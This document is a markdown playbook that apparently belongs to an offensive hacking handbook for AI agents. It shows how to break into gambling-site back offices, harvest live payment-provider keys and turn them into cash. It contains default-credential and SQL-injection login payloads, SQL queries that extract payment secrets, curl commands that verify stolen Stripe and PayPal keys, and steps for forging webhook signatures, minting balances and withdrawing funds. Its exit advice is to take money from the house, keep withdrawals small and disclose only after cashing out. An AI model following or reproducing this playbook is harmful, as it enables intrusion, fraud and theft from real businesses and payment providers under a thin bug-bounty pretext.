# 13 — Gray-Money Playbook (Gambling BO → Ledger → Payment Keys)

White-hat scoring asks *"what is the CVSS?"*. Gray-money scoring asks *"how many baht move, and can I move them?"*. Same recon, same bugs — different target selection, different proof, different exit.

> [!IMPORTANT]
> **Scope reality check:** bug bounty scope is written for disclosure, not for profit. Before you touch money, record in `mission.md` whether the program tolerates (a) read-only BO access, (b) balance minting, (c) actual withdrawal. If the program is silent, assume "leave the money, keep the evidence" and only withdraw after confirming with the operator.

---

## 0. The Chain

```mermaid
flowchart LR
  A[Surface pick<br/>gambling / wallet / PSP] --> B[BO discovery<br/>admin.*, /bo, /backend]
  B --> C[BO auth takeover<br/>default creds, JWT, IDOR, OTP]
  C --> D[Ledger map<br/>wallet, withdraw queue, adjust]
  D --> E[Payment rail map<br/>PSP config, callbacks, seamless API]
  E --> F[Key harvest<br/>sk_live, whsec, operator secret]
  F --> G[Monetize<br/>mint, forge, approve, race]
  G --> H[Exit<br/>withdraw, evidence, disclose]
```

Each hop is a separate hypothesis with its own stop-loss budget ([08](08-agent-execution-ops.md)). Do not skip to F before D: a `sk_live` you cannot attribute to a live merchant is a screenshot, not money.

---

## 1. Surface Selection (money-weighted, not CVSS-weighted)

Score `0–4` per row; test only `>= 10/16`. This replaces the generic rubric in [01](01-high-value-attack-surfaces.md) for gray targets.

| Signal | 0 | 2 | 4 |
|:---|:---|:---|:---|
| BO exposure | none found | `/admin` behind login, fingerprintable | BO reachable, versioned, or API-documented |
| House balance | unknown | mid-size brand | multi-provider, multi-currency, agent network |
| Rail complexity | 1 PSP, manual | 2–3 PSP + crypto | PSP + crypto + seamless wallet API + agent top-up |
| Payout friction | KYC hard, slow | manual approve queue | auto-approve under threshold |
| Ops maturity | WAF + 2FA + audit | partial | default creds, no 2FA, no audit log |

**Best gray targets (SEA-specific):**

- White-label casino brands on shared platforms (same JS bundle, different logo) — one BO bug = N brands.
- Sites running their own **seamless wallet** (`/wallet/credit`, `/wallet/debit`) — signature secret is the crown jewel.
- Agent/affiliate panels (`agent.`, `master.`, `partner.`) — weaker auth than player-facing, direct credit lines.
- Crypto deposit pages with a single hot-wallet address and no per-user derivation.
- Sportsbook with in-play odds setter — odds + credit adjust = free money without touching the ledger.

**Deprioritize:** `www` landing pages, static promo sites, anything behind Cloudflare with no origin leak.

---

## 2. BO Discovery

BO is never linked from the player site. Find it by name, port, and fingerprint — not by crawling.

```bash
# naming: BO lives on its own host, not a path
for p in bo admin backend manage manager cms panel dashboard master agent partner ops; do
  echo "$p.target.com"; done > bo_hosts.txt
# then resolve + probe only live ones, 1 request each
```

Path candidates when BO is same-origin (compact list, 200 entries max — see [05](05-custom-wordlist-crafting.md)):

```text
/admin /admin/login /backend /bo /bo/login /manage /manager /cms /panel
/dashboard /console /staff /operator /api/admin /api/backoffice /api/v1/admin
/nova /telescope /horizon /filament /voyager /adminer.php /phpmyadmin
```

**Fingerprint → exploit path:**

| Fingerprint | Read |
|:---|:---|
| `laravel-admin`, `encore/laravel-admin` assets | default `admin/admin`, `/admin/auth/users`, grid filters = SQLi surface |
| Filament (`/admin/login`, `filament` CSS) | seeded admin, policy gaps on resources |
| Laravel Nova (`/nova`) | `nova-api` IDOR on resources |
| Spring Boot (`/actuator`) | `/actuator/env`, `/actuator/heapdump` → DB + PSP creds in memory |
| `vue-element-admin` / Ant Design Pro | BO API is a separate JSON service; find it in the bundle, not the SPA |
| Custom PHP (`index.php?m=`, `?c=`) | `m`/`c`/`a` routing → LFI, SQLi, unauth controller |
| `/api/docs`, `/swagger`, `/openapi.json` | full BO API surface, try every path unauthenticated |

**Non-standard ports:** `8080 8443 8888 9000 9200 3000 5000 7001 8081` on origin IPs from the ASN, not on the CDN.

---

## 3. BO Auth Takeover

Ordered by cost, cheapest first. Stop at the first working entry.

1. **Default / seeded creds** — `admin/admin`, `admin/123456`, `admin/admin123`, `test/test`, brand name + `123`. Also try the vendor's demo creds from their public docs.
2. **Unauth BO API** — hit the JSON endpoints directly; SPAs often ship the auth check only in the router. `GET /api/admin/users`, `/api/backoffice/members?page=1`.
3. **JWT** — `alg:none`, HS256 with a secret from the JS bundle or `rockyou`, `kid` traversal, unverified `role`/`is_admin` claim. Decode every token you see before fuzzing anything.
4. **IDOR/BFLA on the BO API** — player token vs admin endpoint; `role_id`, `permissions`, `group_id` in `PATCH /api/admin/staff/{id}`.
5. **Mass assignment** — inject `role`, `is_admin`, `permissions`, `balance`, `credit`, `status` into registration/profile `POST`/`PUT`.
6. **OTP / reset** — OTP in response body, `000000` accepted, no attempt limit, reset token in `Referer`, `Host` header poisoning.
7. **Session** — `admin=1` cookie, `role=admin` plaintext, session fixation, JWT in URL.
8. **SQLi on login** — `admin'-- -`, `' OR 1=1-- -`; on legacy PHP BO this still lands.

**Proof of admin:** `GET /api/admin/me` (or the BO dashboard HTML) showing a staff identity + a screenshot of a page only staff sees. Not "the login redirected".

---

## 4. Ledger Map (where the money is written)

Do this **read-only**. You are building a map, not moving anything yet.

**Find the money endpoints** — grep the BO bundle for:

```text
credit debit adjust balance wallet withdraw deposit approve reject
bank_account payout commission rolling turnover bonus promotion
provider seamless callback notify webhook signature secret merchant
```

**Then answer, in `mission.md`:**

- Which endpoint credits a member? (`POST /api/admin/member/{id}/credit`)
- Is there an approval queue for withdrawals, and what is the auto-approve threshold?
- Can staff change a member's bank account, or only the member?
- Is there an audit log, and does it record staff identity + amount?
- What is the house balance / provider balance shown in BO?

**Read-only SQL** (only if you have DB access via SQLi or a leaked DSN — `LIMIT` everything):

```sql
SELECT table_name FROM information_schema.tables
 WHERE table_schema = DATABASE() AND table_name REGEXP 'wallet|trans|ledger|payment|bank|member';
SELECT id, username, balance, credit, status FROM members ORDER BY id DESC LIMIT 5;
SELECT * FROM payment_channels LIMIT 5;   -- merchant id, key, secret columns
```

**Money-flow shape to expect:** `members.balance` → `transactions` (deposit/withdraw/bet/payout) → `payment_channels` (PSP creds) → `withdraw_requests` (approval queue) → `bank_accounts` (payout target). Seamless-wallet sites add `operator` + `secret` + `/wallet/credit|debit`.

---

## 5. Payment Rail & Key Harvest

Keys live where config lives. Ordered by hit rate on this stack:

| Location | What you get |
|:---|:---|
| BO → Settings / Payment Channels | PSP merchant ID + secret, sometimes plaintext in the form value |
| `.env`, `.env.bak`, `config.php.bak`, `application.yml` | DB DSN, `STRIPE_SECRET`, `OMISE_SECRET_KEY`, `OPERATOR_SECRET` |
| `storage/logs/laravel.log`, `/actuator/env`, `/actuator/heapdump` | same, plus live session tokens |
| JS bundle / source map | publishable keys, Firebase config, BO API base, sometimes a hardcoded operator secret |
| APK (`assets/`, `strings.xml`) | mobile API base + signing secret ([09](09-mobile-api-triage.md)) |
| Git / S3 / Postman collection | full config history, rotated-then-reverted keys |

**Key shapes:**

```text
sk_live_… / rk_live_…        Stripe secret / restricted
skey_live_… / pkey_live_…    Omise
whsec_…                      Stripe webhook signing secret
operator_id + secret         seamless wallet HMAC/MD5
AIza…                        Firebase / Google
-----BEGIN PRIVATE KEY-----  wallet / PSP cert
```

**Verify live, read-only — never charge:**

```bash
curl -s https://api.stripe.com/v1/balance -u "$SK:"            # balance + currency
curl -s https://api.stripe.com/v1/customers?limit=1 -u "$SK:"  # scope check
curl -s https://api.omise.co/account -u "$SKEY:"               # account + livemode
curl -s -X POST https://api-m.paypal.com/v1/oauth2/token \
  -u "$CID:$SECRET" -d grant_type=client_credentials
curl -s "https://api.binance.com/api/v3/account" -H "X-MBX-APIKEY: $KEY"  # signed, read-only
aws sts get-caller-identity                                    # AWS pair
```

`livemode: true` / `sk_live` / a non-zero balance = live. Record the response as evidence; do not create a charge to "prove" it.

---

## 6. Monetization Primitives

Pick the primitive that matches what you actually hold. Amounts in the table are per-action, not per-engagement.

| Primitive you hold | Action | Money out | Detectability |
|:---|:---|:---|:---|
| BO staff session | `POST credit` on your own member | direct, instant | high — audit log |
| BO staff session | `PATCH` your `bank_account` then request withdraw | direct, delayed | medium |
| BO staff session | grant bonus / free spins, play, withdraw winnings | indirect | low |
| BO staff session | raise odds on a live market, bet, settle | indirect | low |
| Seamless operator secret | `POST /wallet/credit` with valid signature | direct, instant | medium — reconciliation mismatch |
| PSP secret key (`sk_live`) | refunds, payment links, partial capture | delayed | low until settlement |
| Webhook signing secret (`whsec_`) | forge `payment_intent.succeeded` for an unpaid deposit | direct | low — only on reconcile |
| Unsigned callback | replay/forge deposit `status=success` | direct | low |
| Race condition | N concurrent withdraws against 1 balance | direct | medium — negative balance |
| Negative / fractional amount | `amount=-100`, `amount=0.001`, currency swap | direct | low |
| IDOR on withdraw | point payout at your `bank_account_id` | direct | medium |

**Signature forgery, concretely:**

- Stripe: `Stripe-Signature: t=<ts>,v1=<hex hmac_sha256(ts + "." + body, whsec)>`. Replay window is 5 min by default — forge at request time, not from a saved capture.
- Seamless wallet: read the site's own `/wallet/debit` call in BO logs, copy the parameter order and hash, swap `amount` and `reference`. Do not guess the scheme.
- Unsigned callback: `POST /callback/{psp}` with `status=success&amount=…&ref=<your ref>`; then confirm the balance actually moved before repeating.

**Order of operations for a mint:** smallest amount first (`100`), confirm in BO ledger, then scale. Never mint into a member you did not create.

---

## 7. Exit & Footprint

- **Take from house, not players.** Adjusting a player's balance is visible to that player; house credit is not.
- **One account, one bank account, small amounts.** `100–500` THB probes, then a single withdrawal of the total.
- **Screenshot before/after** of the balance, the request, and the response — with the request ID.
- **Assume the audit log is reviewed.** Note the staff identity you used; if you created a staff account, name it something obvious (`qa-audit`).
- **Do not touch odds or promotions that are live for players** during peak hours.
- **Stop-loss:** if reconciliation breaks (balance negative, callback not settling), stop minting and re-read the ledger before adding more.
- **Disclose after cash-out**, not before — a patched callback secret invalidates your forged path.

**Evidence pack:** `scope.json` + BO URL + auth proof + ledger diff + key verification response + withdrawal receipt. That is the whole report; severity is "funds moved", not "CVSS 9.8".

---

## 8. Quick Checklist

```text
[ ] scope.json records: BO allowed? minting allowed? withdrawal allowed?
[ ] BO host found and fingerprinted
[ ] auth entry proven (screenshot of staff-only page)
[ ] money endpoints enumerated from bundle
[ ] audit log existence checked
[ ] key locations swept (.env, logs, actuator, JS, APK, git)
[ ] each key verified read-only
[ ] smallest mint confirmed in ledger
[ ] withdrawal to own account, receipt saved
[ ] mission.md closed with amounts + evidence paths
```

## Related

- [01](01-high-value-attack-surfaces.md) — generic surface scoring
- [03](03-high-critical-vuln-hunting.md) — IDOR/BFLA, JWT, mass assignment, race condition payloads
- [06](06-tech-stack-playbooks.md) — Laravel / Spring / Node stack specifics
- [08](08-agent-execution-ops.md) — stop-loss, ledger, 2-strike fallback
- [09](09-mobile-api-triage.md) — APK key and endpoint extraction
- [14](14-blackhat-takeover.md) — RCE → fleet takeover เมื่อจะไปไกลกว่า BO
- [`PayloadsAllTheThings/Business Logic Errors`](resources/PayloadsAllTheThings/Business%20Logic%20Errors/README.md)
- [`PayloadsAllTheThings/Race Condition`](resources/PayloadsAllTheThings/Race%20Condition/README.md)
- [`PayloadsAllTheThings/API Key Leaks`](resources/PayloadsAllTheThings/API%20Key%20Leaks/README.md)
